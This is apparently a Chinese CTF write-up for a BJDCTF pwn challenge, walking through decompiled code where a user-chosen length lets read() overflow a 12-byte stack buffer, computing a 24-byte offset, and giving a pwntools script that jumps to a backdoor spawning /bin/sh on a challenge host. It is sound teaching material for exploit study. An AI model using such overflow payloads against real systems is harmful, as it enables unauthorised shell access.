# 分析



## ida的反编译的代码



```c
int __fastcall main(int argc, const char **argv, const char **envp)
{
  _BYTE buf[12]; // [rsp+0h] [rbp-10h] BYREF
  size_t nbytes; // [rsp+Ch] [rbp-4h] BYREF

  setvbuf(stream: stdout, buf: nullptr, modes: 2, n: 0);
  setvbuf(stream: stdin, buf: nullptr, modes: 1, n: 0);
  LODWORD(nbytes) = 0;
  puts(s: "**********************************");
  puts(s: "*     Welcome to the BJDCTF!     *");
  puts(s: "* And Welcome to the bin world!  *");
  puts(s: "*  Let's try to pwn the world!   *");
  puts(s: "* Please told me u answer loudly!*");
  puts(s: "[+]Are u ready?");
  puts(s: "[+]Please input the length of your name:");
  __isoc99_scanf(a1: "%d", &nbytes);
  puts(s: "[+]What's u name?");
  read(fd: 0, buf, (unsigned int)nbytes);
  return 0;
}
```
## 代码分析



```
_BYTE buf[12];
```

 是一个字节数组，长度12



```
size_t nbytes;  
```

定义一个变量nbytes



```
setvbuf(stream: stdout, buf: nullptr, modes: 2, n: 0);
setvbuf(stream: stdin, buf: nullptr, modes: 1, n: 0);
```

设置 标准输出 stdout 和标准输入 stdin 的缓冲方式

```
  [rsp+Ch] [rbp-4h] BYREF 
 LODWORD(nbytes) = 0; 
```

初始化 nbytes，但更准确地说，是把它的低 32 位（低 4 字节）设为 0，变量位于 [rbp-4] 可以看出，本题实际按照 4 字节整数使用它，

因此，4个字节的nbytes



中间puts表示输出字符串并附加换行

```
  __isoc99_scanf(a1: "%d", &nbytes);
```

从键盘输入，赋值给nbytes



```
  read(fd: 0, buf, (unsigned int)nbytes);
```

```
read(fd, buf, count);
     │    │     └─ 最多读取多少字节
     │    └─────── 读取的数据存放到哪里
     └──────────── 从哪里读取
```

**`read(0, buf, nbytes)` 就是把你发送的最多 `nbytes` 个字节原样写入 `buf`；由于长度由你控制且没有边界检查，成为这道题的溢出点。**

## 找到后门

可以在ida中发现

![PixPin_2026-12-19_21-01-39](asset/PixPin_2026-12-19_21-01-39.png)



backdoor里面有

```
__int64 backdoor()
{
  system(command: "/bin/sh");
  return 1;
}
```

shell

因此走到里面即可

地址是backdoor=0x4006E6

## 确定返回地址之前的字节数



                              高地址
                                │
              rbp+0x10  ┌───────┴───────────┐
                        │                   │
              rbp+0x08  ├───────────────────┤
                        │     返回地址       │
                        │     占 8 字节      │ ← 距离 buf 开头 24 字节
                        │                   │    ret 使用它决定跳转位置
              rbp+0x00  ├───────────────────┤
                        │     rbp的旧值     │
                        │     占 8 字节      │ ← 距离 buf 开头 16 字节
                        │                   │    保存调用者的旧 rbp
              rbp-0x04  ├───────────────────┤
                        │     nbytes 区域    │
                        │     占 4 字节      │ ← 距离 buf 开头 12 字节
              rbp-0x10  ├───────────────────┤
                        │                   │
                        │       buf         │
                        │     占 12 字节     │ ← read() 从这里开始写入
                        │                   │
                        └───────────────────┘
                              低地址



因为函数开始的时候，

```
call main
push rbp
```

call main，先将 call 指令的下一条指令地址作为返回地址压栈，然后跳转到 main

例如

```
0x401200: call main
0x401205: mov eax, 0
```

把0x401205入栈

main的地址入栈，然后rbp的旧值入栈，接着是其他变量

因此，字节数是12+4+8=24

24个自己

最后返回地址跳转到后门即可

# python代码

```
from  pwn import *
host="7fsnithlsepq5p7invkl35dssu.env.ctf2.wetolink.com"
r=remote(host, 9997, ssl=True, sni=host)
backdoor=0x4006E6
payload  = b'A' * 24+p64(backdoor)
#  开始
r.sendlineafter(b"length of your name:",b"32")
r.sendafter(b"What's u name?", payload)
r.interactive()
```

需要输入32，是因为read读取字节，读取32个字节

传递payload，进入后面













